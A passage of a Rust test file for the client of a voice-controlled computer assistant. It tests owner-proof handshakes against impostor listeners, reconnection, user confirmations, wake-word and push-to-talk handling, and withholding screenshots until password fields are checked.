    assert!(c.busy(), "the wait keeps the next command queued");
    confirm(&mut brain, &mut c, "k1", 60.0);
    assert_eq!(c.pending_confirms(), ["k1"]);
    assert!(brain.idle(), "nothing is answered before the person");
    take(&events);

    // What the brain sends when a silent recording ends while the task runs.
    brain.say("computer.label.updated", json!({"label": "Working"}));
    c.pump(T).unwrap();
    let seen = take(&events);
    assert!(
        seen.iter()
            .any(|e| matches!(e, SessionEvent::Label(l) if l.label == "Working")),
        "{seen:?}"
    );
    assert!(
        !seen
            .iter()
            .any(|e| matches!(e, SessionEvent::Label(l) if l.label == "Listening")),
        "a silent recording is never task completion: {seen:?}"
    );
    assert_eq!(c.pending_confirms(), ["k1"], "the asked confirmation stays pending");
    assert!(brain.idle(), "no confirmation was denied");
    assert_eq!(c.held(), ["control"], "held input stays");
    assert!(handles.released.borrow().is_empty(), "nothing was let go");
    assert!(c.busy(), "the queued command stays");
    assert!(c.task_running(), "the task stays active");
    // The person can still answer the question the task asked.
    assert!(c.answer_confirm("k1", true).unwrap());
    assert_eq!(
        brain.expect("confirm.reply"),
        json!({"confirm_id": "k1", "approved": true})
    );
}

/// And with no task running, the completion label still ends the push to
/// talk quietly, as before: the app returns to idle with no banner.
#[test]
fn a_silent_recording_without_a_task_still_ends_quietly() {
    let (mut c, mut brain, events) = app_session(app_config());
    assert!(!c.task_running());
    brain.say("computer.label.updated", json!({"label": "Listening"}));
    c.pump(T).unwrap();
    let seen = take(&events);
    assert!(
        matches!(&seen[..], [SessionEvent::Label(l)] if l.label == "Listening"),
        "{seen:?}"
    );
    assert!(brain.idle(), "nothing is sent back");
}

#[test]
fn the_end_of_a_task_withdraws_a_pending_confirmation() {
    let (mut c, mut brain, events) = app_session(app_config());
    confirm(&mut brain, &mut c, "k4", 60.0);
    take(&events);
    brain.say("computer.label.updated", json!({"label": "Listening"}));
    c.pump(T).unwrap();
    assert_eq!(
        brain.expect("confirm.reply"),
        json!({"confirm_id": "k4", "approved": false})
    );
    assert!(c.pending_confirms().is_empty());
}

// ------------------------------------------------------------------ the driver

/// Every brain end the driver connects to, in order.
fn connector() -> (
    impl FnMut() -> Result<MemTransport, String> + Send + 'static,
    Receiver<MemTransport>,
) {
    let (tx, rx) = channel();
    let connect = move || {
        let (client_end, brain_end) = mem_pair();
        tx.send(brain_end).map_err(|_| "test over".to_string())?;
        Ok(client_end)
    };
    (connect, rx)
}

fn wait_for(events: &Receiver<SessionEvent>, what: impl Fn(&SessionEvent) -> bool) -> SessionEvent {
    let deadline = Instant::now() + Duration::from_secs(5);
    loop {
        let left = deadline.saturating_duration_since(Instant::now());
        match events.recv_timeout(left) {
            Ok(e) if what(&e) => return e,
            Ok(_) => {}
            Err(e) => panic!("no such event: {e}"),
        }
    }
}

/// S5: the owner source refuses when the listener that answered is not
/// our brain (BrainHost::owner checks the port's owner after the socket
/// opened). Then nothing goes to it, not even session.create, and the
/// driver tries again later.
#[test]
fn the_driver_sends_nothing_to_a_listener_the_owner_source_refuses() {
    let (connect, brains) = connector();
    let mut asked = 0u32;
    let opts = DriverOptions {
        owner: Some(Box::new(move |_| {
            asked += 1;
            if asked == 1 {
                return Err("the brain's port is held by another program".into());
            }
            Ok(OwnerAuth {
                nonce: format!("{asked:0>32}"),
                app_proof: "1".repeat(64),
                expected_brain_proof: "2".repeat(64),
            })
        })),
        retry_first: Duration::from_millis(20),
        retry_max: Duration::from_millis(50),
        create_timeout: Duration::from_secs(2),
        ..Default::default()
    };
    let h = spawn_session_with(
        app_config(),
        connect,
        || Ok(fakes::backends(None).0),
        || Ok(Box::new(Vec::new)),
        opts,
    )
    .unwrap();
    let mut squatter = Brain(brains.recv_timeout(T).unwrap());
    let why = wait_for(&h.rx, |e| matches!(e, SessionEvent::Disconnected { .. }));
    assert!(
        matches!(&why, SessionEvent::Disconnected { reason, .. } if reason.contains("another program")),
        "{why:?}"
    );
    let mut brain = Brain(brains.recv_timeout(T).unwrap());
    // The squatter got nothing at all; the reconnect hung up on it.
    assert_eq!(squatter.0.recv(T).unwrap(), Some(Incoming::Closed));
    assert_eq!(
        brain.expect("session.create")["owner_nonce"],
        json!(format!("{:0>32}", 2))
    );
    h.shutdown();
}

#[test]
fn a_timed_out_owner_handshake_closes_before_retry_and_the_next_start_succeeds() {
    let (client, peer) = mem_pair();
    let mut first = Brain(peer);
    let mut cfg = app_config();
    let auth = |digit: &str| OwnerAuth {
        nonce: digit.repeat(64),
        app_proof: "1".repeat(64),
        expected_brain_proof: "2".repeat(64),
    };
    cfg.owner = Some(auth("a"));
    let mut c = Client::new(cfg, client, fakes::backends(None).0);
    let events: Events = Rc::default();
    let sink = events.clone();
    c.set_event_sink(Box::new(move |e| sink.borrow_mut().push(e)));
    assert!(c.start(Duration::ZERO).is_err());
    first.expect("session.create");
    assert_eq!(first.0.recv(T).unwrap(), Some(Incoming::Closed));
    assert!(c.link_broken() && c.session.is_none());
    assert!(take(&events).is_empty());

    let (next, peer) = mem_pair();
    c.replace_transport(next);
    c.cfg.owner = Some(auth("b"));
    let mut second = Brain(peer);
    second.say(
        "session.created",
        json!({"session":"s_1", "brain":"heffy/0.2", "owner_proof":"2".repeat(64)}),
    );
    c.start(T).unwrap();
    assert_eq!(second.expect("session.create")["owner_nonce"], "b".repeat(64));
    assert!(matches!(&take(&events)[..], [SessionEvent::Connected(_)]));
}

#[test]
fn the_driver_runs_a_request_asks_and_reconnects() {
    let (connect, brains) = connector();
    let woken = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let w = woken.clone();
    let mut owners = 0u32;
    let opts = DriverOptions {
        owner: Some(Box::new(move |_| {
            owners += 1;
            Ok(OwnerAuth {
                nonce: format!("{owners:0>32}"),
                app_proof: "1".repeat(64),
                expected_brain_proof: "2".repeat(64),
            })
        })),
        waker: Some(std::sync::Arc::new(move || {
            w.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        })),
        retry_first: Duration::from_millis(20),
        retry_max: Duration::from_millis(50),
        create_timeout: Duration::from_secs(2),
        ..Default::default()
    };
    let h = spawn_session_with(
        app_config(),
        connect,
        || Ok(fakes::backends(None).0),
        || Ok(Box::new(Vec::new)),
        opts,
    )
    .unwrap();

    // First connection.
    let mut brain = Brain(brains.recv_timeout(T).unwrap());
    let create = brain.expect("session.create");
    assert_eq!(create["owner_nonce"], json!(format!("{:0>32}", 1)));
    assert!(create["capabilities"].as_array().unwrap().contains(&json!("wake.talk")));
    brain.say(
        "session.created",
        json!({"session": "s_1", "brain": "heffy/0.2", "owner_proof": "2".repeat(64), "wake": true}),
    );
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Connected(_)));
    assert!(woken.load(std::sync::atomic::Ordering::SeqCst) > 0);

    // A request gets a fresh frame first.
    h.send(Inbound::Memory("Stated preferences: I use Edge".into()));
    assert_eq!(
        brain.expect("memory.set")["text"],
        json!("Stated preferences: I use Edge")
    );
    // Wake word listening, and what the brain says about it.
    h.send(Inbound::WakeStart {
        words: vec!["Heffy".into()],
        sensitivity: WakeSensitivity::High,
        talk_idle_s: Some(30),
    });
    assert_eq!(
        brain.expect("wake.start"),
        json!({"words": ["Heffy"], "sensitivity": "high", "talk_idle_s": 30})
    );
    brain.say(
        "wake.state",
        json!({"on": true, "word": "Heffy", "heard_as": ["HEH-fee", "хеффи"]}),
    );
    let SessionEvent::WakeState(w) = wait_for(&h.rx, |e| matches!(e, SessionEvent::WakeState(_))) else {
        unreachable!()
    };
    assert!(w.on && w.heard_as.unwrap()[1] == "хеффи");
    brain.say("wake.detected", json!({"word": "Heffy", "at": 3.5}));
    wait_for(
        &h.rx,
        |e| matches!(e, SessionEvent::WakeDetected(d) if d.word == "Heffy"),
    );
    brain.say("wake.ended", json!({"heard": true}));
    wait_for(&h.rx, |e| *e == SessionEvent::WakeEnded(WakeEnded { heard: true }));
    // Only the controller can confirm the microphone was open and unmuted.
    assert!(brain.idle());
    h.send(Inbound::WakeSound(Sound::Playing));
    brain.expect("wake.sound");
    assert_eq!(brain.expect("media")["kind"], json!(1));
    brain.expect("media.frame.meta");
    h.send(Inbound::Ask {
        text: "show me a dry run".into(),
        replay: false,
    });
    assert_eq!(brain.expect("media")["kind"], json!(1));
    brain.expect("media.frame.meta");
    assert_eq!(brain.expect("input.text.append")["text"], json!("show me a dry run"));

    // A running task gets frames on the heartbeat; commands run.
    brain.say(
        "task.updated",
        json!({"task_id": 1, "state": "active", "title": "show me a dry run"}),
    );
    brain.say(
        "computer.commands",
        json!({"cmds": [{"cmd_id": "c1", "line": "click 640 360", "frame_seq": 1, "mode": "dry-run"}]}),
    );
    let r = brain.until("computer.command.results");
    assert_eq!(r["results"][0]["ok"], json!(true));
    wait_for(&h.rx, |e| matches!(e, SessionEvent::CommandDone { ok: true, .. }));
    assert_eq!(
        brain.until("media")["kind"],
        json!(1),
        "heartbeat frame while the task runs"
    );

    // The pointer goes out in client.state.
    h.send(Inbound::ClientState {
        pointer: Point { x: 612.4, y: 380.0 },
        frontmost: None,
    });
    let state = brain.until("client.state");
    assert_eq!(state["pointer"], json!({"x": 612.0, "y": 380.0}));

    // A confirmation is asked, answered through the handle.
    brain.say(
        "confirm.request",
        json!({"confirm_id": "k1", "cmd_id": "c2", "summary": "press return", "countdown_s": 60}),
    );
    let SessionEvent::ConfirmAsk(ask) = wait_for(&h.rx, |e| matches!(e, SessionEvent::ConfirmAsk(_))) else {
        unreachable!()
    };
    h.send(Inbound::Confirm {
        id: ask.confirm_id,
        ok: true,
    });
    assert_eq!(
        brain.until("confirm.reply"),
        json!({"confirm_id": "k1", "approved": true})
    );

    // Push to talk.
    h.send(Inbound::Audio(vec![0; 1920].into()));
    h.send(Inbound::AudioEnd {
        pointer: Some(Point { x: 1.0, y: 2.0 }),
    });
    let mut audio = brain.until("media");
    while audio["kind"] == json!(1) {
        audio = brain.until("media"); // the fresh frame goes first
    }
    assert_eq!((audio["kind"].clone(), audio["seq"].clone()), (json!(2), json!(1)));
    assert_eq!(brain.until("input.audio.end"), json!({"pointer": {"x": 1.0, "y": 2.0}}));

    // The brain goes away: the driver says so and connects again, with a
    // fresh owner nonce, and sends the memory again.
    drop(brain);
    wait_for(&h.rx, |e| {
        matches!(e, SessionEvent::Disconnected { retry_in: Some(_), .. })
    });
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Connecting { attempt: 1 }));
    let mut brain = Brain(brains.recv_timeout(Duration::from_secs(2)).unwrap());
    let create = brain.expect("session.create");
    assert_eq!(create["owner_nonce"], json!(format!("{:0>32}", 2)));
    brain.say(
        "session.created",
        json!({"session": "s_2", "brain": "heffy/0.2", "owner_proof": "2".repeat(64), "wake": true}),
    );
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Connected(c) if c.session == "s_2"));
    assert_eq!(
        brain.until("memory.set")["text"],
        json!("Stated preferences: I use Edge")
    );
    // The driver does not listen for the name again by itself (S20): the app
    // asks once it sees the new brain says it can, and opens the microphone
    // only after that brain's wake.state.
    let quiet_until = Instant::now() + Duration::from_millis(400);
    while Instant::now() < quiet_until {
        if let Some(m) = brain.0.recv(Duration::from_millis(50)).unwrap() {
            let (k, _) = Brain::decode(m);
            assert_ne!(k, "wake.start", "not re-sent by the driver");
        }
    }
    h.send(Inbound::WakeStart {
        words: vec!["Heffy".into()],
        sensitivity: WakeSensitivity::High,
        talk_idle_s: None,
    });
    assert_eq!(
        brain.until("wake.start"),
        json!({"words": ["Heffy"], "sensitivity": "high"})
    );
    h.send(Inbound::WakeStop);
    assert_eq!(brain.until("wake.stop"), json!({}));

    // Stop and Resume through the handle.
    h.send(Inbound::Stop);
    assert_eq!(brain.until("computer.input.nack")["scope"], json!("escape"));
    wait_for(&h.rx, |e| *e == SessionEvent::Stopped);
    h.send(Inbound::Resume);
    wait_for(&h.rx, |e| *e == SessionEvent::Resumed);

    h.send(Inbound::Shutdown);
    wait_for(&h.rx, |e| *e == SessionEvent::Closed);
    h.shutdown();
}

#[test]
fn the_driver_reports_backends_that_fail_and_ends() {
    let (connect, _brains) = connector();
    let h = spawn_session_with(
        app_config(),
        connect,
        || Err("no display".to_string()),
        || Ok(Box::new(Vec::new)),
        DriverOptions::default(),
    )
    .unwrap();
    let e = wait_for(&h.rx, |e| matches!(e, SessionEvent::Error { .. }));
    assert_eq!(
        e,
        SessionEvent::Error {
            code: "backends".into(),
            message: "no display".into()
        }
    );
    wait_for(&h.rx, |e| *e == SessionEvent::Closed);
    h.shutdown();
}

#[test]
fn requests_while_offline_say_so_and_shutdown_ends_the_wait() {
    // A brain that never answers: every connection fails.
    let h = spawn_session_with(
        app_config(),
        || -> Result<MemTransport, String> { Err("cannot reach the brain: refused".into()) },
        || Ok(fakes::backends(None).0),
        || Err("hooks unavailable".to_string()),
        DriverOptions {
            retry_first: Duration::from_millis(200),
            retry_max: Duration::from_millis(200),
            ..Default::default()
        },
    )
    .unwrap();
    wait_for(
        &h.rx,
        |e| matches!(e, SessionEvent::Error { code, .. } if code == "monitor"),
    );
    let lost = wait_for(&h.rx, |e| matches!(e, SessionEvent::Disconnected { .. }));
    assert!(matches!(lost, SessionEvent::Disconnected { reason, .. } if reason.contains("refused")));
    h.send(Inbound::Ask {
        text: "hi".into(),
        replay: false,
    });
    wait_for(
        &h.rx,
        |e| matches!(e, SessionEvent::Error { code, .. } if code == "offline"),
    );
    let started = Instant::now();
    h.shutdown();
    assert!(started.elapsed() < Duration::from_secs(2));
}

#[test]
fn the_driver_sends_nothing_more_to_a_brain_that_failed_the_owner_proof() {
    let (connect, brains) = connector();
    let mut n = 0u32;
    let h = spawn_session_with(
        app_config(),
        connect,
        || Ok(fakes::backends(None).0),
        || Ok(Box::new(Vec::new)),
        DriverOptions {
            owner: Some(Box::new(move |_| {
                n += 1;
                Ok(OwnerAuth {
                    nonce: format!("{n:0>32}"),
                    app_proof: "1".repeat(64),
                    expected_brain_proof: "2".repeat(64),
                })
            })),
            retry_first: Duration::from_millis(300),
            retry_max: Duration::from_millis(300),
            create_timeout: Duration::from_millis(500),
            ..Default::default()
        },
    )
    .unwrap();
    let mut impostor = Brain(brains.recv_timeout(T).unwrap());
    impostor.expect("session.create");
    impostor.say(
        "session.created",
        json!({"session": "s_x", "brain": "heffy/0.2", "owner_proof": "9".repeat(64)}),
    );
    wait_for(
        &h.rx,
        |e| matches!(e, SessionEvent::Error { code, .. } if code == "unverified_brain"),
    );
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Disconnected { .. }));
    // Stop while offline stops locally and tells the impostor nothing.
    h.send(Inbound::Stop);
    h.send(Inbound::ClientState {
        pointer: Point { x: 1.0, y: 1.0 },
        frontmost: None,
    });
    wait_for(&h.rx, |e| *e == SessionEvent::Stopped);
    let mut next = Brain(brains.recv_timeout(Duration::from_secs(2)).unwrap());
    // The reconnect closed the impostor's socket; nothing else reached it.
    assert_eq!(impostor.0.recv(T).unwrap(), Some(Incoming::Closed));
    assert_eq!(
        next.expect("session.create")["owner_nonce"],
        json!(format!("{:0>32}", 2))
    );
    h.shutdown();
}

/// A capture that holds its first `held` frames (password fields not yet
/// checked, as the Windows capture says), then gives the fixture.
struct HeldCapture {
    inner: fakes::FakeCapture,
    held: std::sync::Arc<std::sync::atomic::AtomicI32>,
}

impl heffy_client_core::backend::Capture for HeldCapture {
    fn displays(&self) -> Vec<DisplayInfo> {
        self.inner.displays()
    }
    fn display_bounds(&self, display: u32) -> Option<[f64; 4]> {
        self.inner.display_bounds(display)
    }
    fn windows(&self) -> Vec<heffy_client_core::privacy::WindowInfo> {
        self.inner.windows()
    }
    fn grab(
        &mut self,
        display: u32,
        plan: &heffy_client_core::privacy::CapturePlan,
    ) -> Result<heffy_client_core::backend::Frame, String> {
        if self.held.fetch_sub(1, std::sync::atomic::Ordering::SeqCst) > 0 {
            return Err("frame held: the windows in it have not been checked for password fields yet".into());
        }
        self.inner.grab(display, plan)
    }
}

type Held = std::sync::Arc<std::sync::atomic::AtomicI32>;

fn held_driver(held: i32) -> (heffy_client_core::driver::SessionHandle, Brain) {
    let (h, brain, _) = held_driver_with(held);
    (h, brain)
}

fn held_driver_with(held: i32) -> (heffy_client_core::driver::SessionHandle, Brain, Held) {
    let (h, brain, handle, _) = reconnecting_driver(held);
    (h, brain, handle)
}

fn reconnecting_driver(
    held: i32,
) -> (
    heffy_client_core::driver::SessionHandle,
    Brain,
    Held,
    Receiver<MemTransport>,
) {
    let (connect, brains) = connector();
    let held = std::sync::Arc::new(std::sync::atomic::AtomicI32::new(held));
    let handle = held.clone();
    let h = spawn_session_with(
        app_config(),
        connect,
        move || {
            let mut b = fakes::backends(None).0;
            b.capture = Box::new(HeldCapture {
                inner: fakes::FakeCapture::new(),
                held,
            });
            Ok(b)
        },
        || Ok(Box::new(Vec::new)),
        DriverOptions::default(),
    )
    .unwrap();
    let mut brain = Brain(brains.recv_timeout(T).unwrap());
    brain.expect("session.create");
    brain.say("session.created", json!({"session": "s_1", "brain": "heffy/0.2"}));
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Connected(_)));
    (h, brain, handle, brains)
}

// N1: the first connection's picture and sound belong to that connection.
fn interrupted_talk(held: i32) {
    let (h, mut first, capture, brains) = reconnecting_driver(held);
    h.send(Inbound::Audio(vec![1; 960].into()));
    // A marker after the chunk, even if the driver had to buffer it.
    h.send(Inbound::Memory("ready".into()));
    first.until("memory.set");
    first.0.close();
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Disconnected { .. }));
    capture.store(0, std::sync::atomic::Ordering::SeqCst);
    let mut next = Brain(brains.recv_timeout(Duration::from_secs(3)).unwrap());
    next.expect("session.create");
    next.say("session.created", json!({"session": "s_2", "brain": "heffy/0.2"}));
    next.expect("memory.set");

    h.send(Inbound::Audio(vec![2; 960].into()));
    h.send(Inbound::AudioEnd { pointer: None });
    h.send(Inbound::Memory("ended".into()));
    loop {
        let (kind, data) = next.next();
        if kind == "memory.set" {
            assert_eq!(data["text"], "ended");
            break;
        }
        assert_eq!(
            kind, "client.state",
            "interrupted utterance reached a new session: {data}"
        );
    }
    wait_for(
        &h.rx,
        |e| matches!(e, SessionEvent::Error { code, .. } if code == "offline"),
    );

    h.send(Inbound::Audio(vec![3; 480].into()));
    h.send(Inbound::AudioEnd { pointer: None });
    assert_eq!(next.until("media")["kind"], 1);
    let sound = next.until("media");
    assert_eq!((sound["kind"].as_u64(), sound["len"].as_u64()), (Some(2), Some(480)));
    next.until("input.audio.end");
    h.shutdown();
}

#[test]
fn reconnect_discards_buffered_talk() {
    interrupted_talk(i32::MAX);
}

#[test]
fn reconnect_discards_partially_streamed_talk() {
    interrupted_talk(0);
}

/// The accessibility of a person who can move to another field at any time.
struct MovingFocus(std::sync::Arc<std::sync::Mutex<&'static str>>);

impl heffy_client_core::backend::Accessibility for MovingFocus {
    fn tree(
        &mut self,
        _target: heffy_client_core::privacy::TargetBinding,
        _region: [f64; 4],
        _frame: [u32; 2],
    ) -> Result<Vec<heffy_client_core::privacy::AxNode>, String> {
        Ok(Vec::new())
    }
    fn act(
        &mut self,
        _target: heffy_client_core::privacy::TargetBinding,
        _element: &heffy_client_core::protocol::AxElement,
        _action: &heffy_client_core::backend::AxAction,
    ) -> Result<&'static str, String> {
        Err("not used".into())
    }
    fn focused(
        &mut self,
        _target: Option<heffy_client_core::privacy::TargetBinding>,
    ) -> Option<heffy_client_core::backend::Focused> {
        Some(heffy_client_core::backend::Focused {
            role: "field".into(),
            title: (*self.0.lock().unwrap()).into(),
            context: None,
            program: None,
            page: None,
            named_by: None,
        })
    }
}

/// A request after the name tells the brain which field has the focus now,
/// before the frame it is judged on.
#[test]
fn a_request_after_the_name_reports_the_focus_before_its_frame() {
    let (connect, brains) = connector();
    let focus = std::sync::Arc::new(std::sync::Mutex::new("Search"));
    let ax = focus.clone();
    let h = spawn_session_with(
        app_config(),
        connect,
        move || {
            let mut b = fakes::backends(None).0;
            b.ax = Box::new(MovingFocus(ax));
            Ok(b)
        },
        || Ok(Box::new(Vec::new)),
        DriverOptions::default(),
    )
    .unwrap();
    let mut brain = Brain(brains.recv_timeout(T).unwrap());
    brain.expect("session.create");
    brain.say(
        "session.created",
        json!({"session": "s_1", "brain": "heffy/0.2", "wake": true}),
    );
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Connected(_)));
    h.send(Inbound::WakeStart {
        words: vec!["Heffy".into()],
        sensitivity: WakeSensitivity::Normal,
        talk_idle_s: None,
    });
    brain.until("wake.start");
    brain.say("wake.state", json!({"on": true, "word": "Heffy"}));
    brain.say("wake.detected", json!({"word": "Heffy", "at": 1.0}));
    brain.say("wake.ended", json!({"heard": true}));
    wait_for(&h.rx, |e| {
        matches!(e, SessionEvent::WakeEnded(WakeEnded { heard: true }))
    });
    // As the app does: where the pointer is, which the fake cannot tell.
    h.send(Inbound::ClientState {
        pointer: Point { x: 10.0, y: 10.0 },
        frontmost: None,
    });
    *focus.lock().unwrap() = "Password";
    h.send(Inbound::WakeSound(Sound::Silent));
    let mut seen = Vec::new();
    let deadline = Instant::now() + Duration::from_secs(5);
    while Instant::now() < deadline && !seen.iter().any(|(k, _): &(String, Value)| k == "media.frame.meta") {
        if let Some(m) = brain.0.recv(Duration::from_millis(50)).unwrap() {
            seen.push(Brain::decode(m));
        }
    }
    let frame = seen.iter().position(|(k, _)| k == "media").expect("a frame");
    assert!(
        seen[..frame]
            .iter()
            .any(|(k, d)| k == "client.state" && d["ax_focus"]["title"] == json!("Password")),
        "{seen:?}"
    );
    h.shutdown();
}

/// N1: push to talk without a frame. The utterance is not sent, and none
/// of its sound reaches the brain either (the brain keeps sound until
/// input.audio.end, so it would be glued in front of the next utterance).
/// The next utterance goes out alone, after its frame.
#[test]
fn an_utterance_without_a_frame_is_dropped_whole() {
    let (h, mut brain, held) = held_driver_with(i32::MAX);
    h.send(Inbound::Audio(vec![1; 1920].into()));
    h.send(Inbound::AudioEnd { pointer: None });
    wait_for(
        &h.rx,
        |e| matches!(e, SessionEvent::Error { code, .. } if code == "no_frame"),
    );
    let deadline = Instant::now() + Duration::from_millis(300);
    while Instant::now() < deadline {
        if let Some(m) = brain.0.recv(Duration::from_millis(50)).unwrap() {
            let (k, d) = Brain::decode(m);
            assert!(k == "client.state", "nothing but state reaches the brain: {k} {d}");
        }
    }
    held.store(0, std::sync::atomic::Ordering::SeqCst);
    h.send(Inbound::Audio(vec![2; 960].into()));
    h.send(Inbound::AudioEnd { pointer: None });
    let mut seen = Vec::new();
    let deadline = Instant::now() + Duration::from_secs(3);
    while Instant::now() < deadline && !seen.iter().any(|(k, _): &(String, Value)| k == "input.audio.end") {
        if let Some(m) = brain.0.recv(Duration::from_millis(100)).unwrap() {
            let (k, d) = Brain::decode(m);
            if k != "client.state" {
                seen.push((k, d));
            }
        }
    }
    let kinds: Vec<String> = seen
        .iter()
        .map(|(k, d)| {
            if k == "media" {
                format!("media:{}", d["kind"])
            } else {
                k.clone()
            }
        })
        .collect();
    assert_eq!(
        kinds,
        [
            "media:1",
            "media.frame.meta",
            "media:2",
            "media:1",
            "media.frame.meta",
            "input.audio.end"
        ],
        "a frame at the start, the sound streamed, a frame at the end"
    );
    let sound: Vec<&Value> = seen
        .iter()
        .filter(|(k, d)| k == "media" && d["kind"] == json!(2))
        .map(|(_, d)| d)
        .collect();
    assert_eq!(sound.len(), 1);
    assert_eq!(sound[0]["len"], json!(960), "only the new utterance's sound");

    // A frame at the start but none at the end: the sound already went out
    // after that frame, so the utterance ends; it is not left hanging.
    h.send(Inbound::Audio(vec![3; 960].into()));
    assert_eq!(brain.until("media")["kind"], json!(1));
    held.store(i32::MAX, std::sync::atomic::Ordering::SeqCst);
    h.send(Inbound::AudioEnd { pointer: None });
    brain.until("input.audio.end");
    h.shutdown();
}

/// Stop while the talk keys are held throws away the sound the driver kept
/// for that recording (it had no frame yet, so none of it reached the
/// brain): the release ends it empty, and the next press works as usual.
#[test]
fn stop_discards_the_buffered_sound_of_a_held_recording() {
    let (h, mut brain, held) = held_driver_with(i32::MAX);
    h.send(Inbound::TalkStart);
    h.send(Inbound::Audio(vec![1; 1920].into()));
    h.send(Inbound::Stop);
    assert_eq!(brain.until("computer.input.nack")["scope"], json!("escape"));
    wait_for(&h.rx, |e| *e == SessionEvent::Stopped);
    held.store(0, std::sync::atomic::Ordering::SeqCst);
    h.send(Inbound::Audio(vec![2; 960].into()));
    h.send(Inbound::AudioEnd { pointer: None });
    h.send(Inbound::Memory("ended".into()));
    let mut ended = false;
    loop {
        let (kind, data) = brain.next();
        if kind == "memory.set" {
            assert_eq!(data["text"], "ended");
            break;
        }
        ended |= kind == "input.audio.end";
        assert!(
            kind != "media" || data["kind"] != json!(2),
            "no sound of the stopped recording reaches the brain: {data}"
        );
    }
    assert!(ended, "the release still ends the recording, empty");
    // The next press: resumed, streamed and ended as usual.
    h.send(Inbound::Resume);
    h.send(Inbound::TalkStart);
    h.send(Inbound::Audio(vec![3; 480].into()));
    h.send(Inbound::AudioEnd { pointer: None });
    let sound = brain.until("media");
    let sound = if sound["kind"] == json!(1) {
        brain.until("media")
    } else {
        sound
    };
    assert_eq!((sound["kind"].as_u64(), sound["len"].as_u64()), (Some(2), Some(480)));
    brain.until("input.audio.end");
    h.shutdown();
}

/// Stop right after the press, before any sound: what is said after the
/// Stop, keys still held, starts nothing at the release either.
#[test]
fn stop_before_the_first_sound_discards_the_held_recording() {
    let (h, mut brain, _held) = held_driver_with(0);
    h.send(Inbound::TalkStart);
    h.send(Inbound::Stop);
    assert_eq!(brain.until("computer.input.nack")["scope"], json!("escape"));
    h.send(Inbound::Audio(vec![2; 960].into()));
    h.send(Inbound::AudioEnd { pointer: None });
    h.send(Inbound::Memory("ended".into()));
    loop {
        let (kind, data) = brain.next();
        if kind == "memory.set" {
            break;
        }
        assert!(
            kind != "media" || data["kind"] != json!(2),
            "no sound said after the Stop reaches the brain: {data}"
        );
    }
    h.shutdown();
}

/// N1: the first frame after a pause can be held for a moment (the
/// password scan of the windows in it is not done yet). A request waits for
/// a real frame and goes out after it, so the brain never plans its first
/// turn on the previous task's screenshot.
#[test]
fn a_request_waits_for_a_held_frame_and_goes_out_after_a_real_one() {
    let (h, mut brain) = held_driver(2);
    h.send(Inbound::Ask {
        text: "what is on the screen".into(),
        replay: false,
    });
    let deadline = Instant::now() + Duration::from_secs(5);
    let mut order = Vec::new();
    while Instant::now() < deadline && !order.iter().any(|k: &String| k == "input.text.append") {
        if let Some(m) = brain.0.recv(Duration::from_millis(100)).unwrap() {
            order.push(Brain::decode(m).0);
        }
    }
    assert_eq!(
        order.iter().filter(|k| *k != "client.state").collect::<Vec<_>>(),
        ["media", "media.frame.meta", "input.text.append"],
        "a frame first, then the request"
    );
    h.shutdown();
}

/// N1: when no frame comes at all, the request is not sent on an old one:
/// the user is told why, and the brain gets nothing.
#[test]
fn a_request_without_any_frame_is_not_sent_and_the_user_hears_why() {
    let (h, mut brain) = held_driver(i32::MAX);
    h.send(Inbound::Ask {
        text: "what is on the screen".into(),
        replay: false,
    });
    expect_no_frame(&h, &mut brain);
    h.shutdown();
}

#[test]
fn replay_and_live_cannot_reuse_an_old_frame() {
    let (h, mut brain, capture) = held_driver_with(0);
    h.send(Inbound::Ask {
        text: "first".into(),
        replay: false,
    });
    brain.until("input.text.append");
    capture.store(i32::MAX, std::sync::atomic::Ordering::SeqCst);
    h.send(Inbound::Ask {
        text: "first".into(),
        replay: true,
    });
    expect_no_frame(&h, &mut brain);
    h.send(Inbound::LiveStart {
        provider: None,
        speak: false,
    });
    expect_no_frame(&h, &mut brain);
    h.shutdown();
}

fn expect_no_frame(h: &heffy_client_core::driver::SessionHandle, brain: &mut Brain) {
    let SessionEvent::Error { message, .. } = wait_for(
        &h.rx,
        |e| matches!(e, SessionEvent::Error { code, .. } if code == "no_frame"),
    ) else {
        unreachable!()
    };
    assert!(message.contains("password fields"), "{message}");
    let deadline = Instant::now() + Duration::from_millis(500);
    while Instant::now() < deadline {
        if let Some(m) = brain.0.recv(Duration::from_millis(50)).unwrap() {
            let (k, d) = Brain::decode(m);
            assert!(k == "client.state", "nothing but state reaches the brain: {k} {d}");
        }
    }
}

/// Like [`held_driver_with`], with a brain that can listen for the name.
fn held_wake_driver(held: i32) -> (heffy_client_core::driver::SessionHandle, Brain, Held) {
    let held = std::sync::Arc::new(std::sync::atomic::AtomicI32::new(held));
    let handle = held.clone();
    let (h, brain) = wake_driver(move || {
        Box::new(HeldCapture {
            inner: fakes::FakeCapture::new(),
            held,
        })
    });
    (h, brain, handle)
}

/// A driver with this capture, connected to a brain that listens for "Heffy".
fn wake_driver(
    capture: impl FnOnce() -> Box<dyn heffy_client_core::backend::Capture> + Send + 'static,
) -> (heffy_client_core::driver::SessionHandle, Brain) {
    let backends = move || {
        let mut b = fakes::backends(None).0;
        b.capture = capture();
        b
    };
    wake_driver_with(backends, DriverOptions::default())
}

/// The same with these backends and options.
fn wake_driver_with(
    backends: impl FnOnce() -> heffy_client_core::backend::Backends + Send + 'static,
    opts: DriverOptions,
) -> (heffy_client_core::driver::SessionHandle, Brain) {
    let (connect, brains) = connector();
    let h = spawn_session_with(
        app_config(),
        connect,
        move || Ok(backends()),
        || Ok(Box::new(Vec::new)),
        opts,
    )
    .unwrap();
    let mut brain = Brain(brains.recv_timeout(T).unwrap());
    brain.expect("session.create");
    brain.say(
        "session.created",
        json!({"session": "s_1", "brain": "heffy/0.2", "wake": true}),
    );
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Connected(_)));
    h.send(Inbound::WakeStart {
        words: vec!["Heffy".into()],
        sensitivity: WakeSensitivity::Normal,
        talk_idle_s: None,
    });
    brain.until("wake.start");
    brain.say("wake.state", json!({"on": true, "word": "Heffy"}));
